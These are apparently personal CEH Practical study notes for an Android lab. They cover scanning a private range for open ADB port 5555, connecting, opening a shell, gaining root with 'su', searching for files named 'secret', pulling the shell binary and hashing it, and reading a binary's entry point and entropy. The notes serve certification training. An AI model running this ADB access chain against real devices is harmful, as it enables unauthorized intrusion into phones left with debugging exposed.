## ADB

- install adb

```bash
sudo apt install adb
```

- scan target

```bash
nmap -p5555 10.10.10.10-16
```

- connect

```bash
adb connect  10.10.10.14:5555
```

- check device

```bash
adb devices
```

- enter android shell

```bash
adb shell
```

- root

```bash
su -
```

- find flag

```bash
find / -iname *secret* 2>/dev/null
```

- find shell

```bash
find / -iname sh 2>/dev/null
```

- pull file

```bash
adb pull /system/bin/sh
```

- sha384

```bash
shasum -a 384 sh
```

## THE

- Select advance

- entry point ⇒ `004690`

- entropy (>7.5 may be blocked) ⇒`6.33096`

[![](https://conflick0.github.io/CEH/ceh_practical/10_android/Untitled.png)](https://conflick0.github.io/CEH/ceh_practical/10_android/Untitled.png)

[![](https://conflick0.github.io/CEH/ceh_practical/10_android/Untitled%201.png)](https://conflick0.github.io/CEH/ceh_practical/10_android/Untitled%201.png)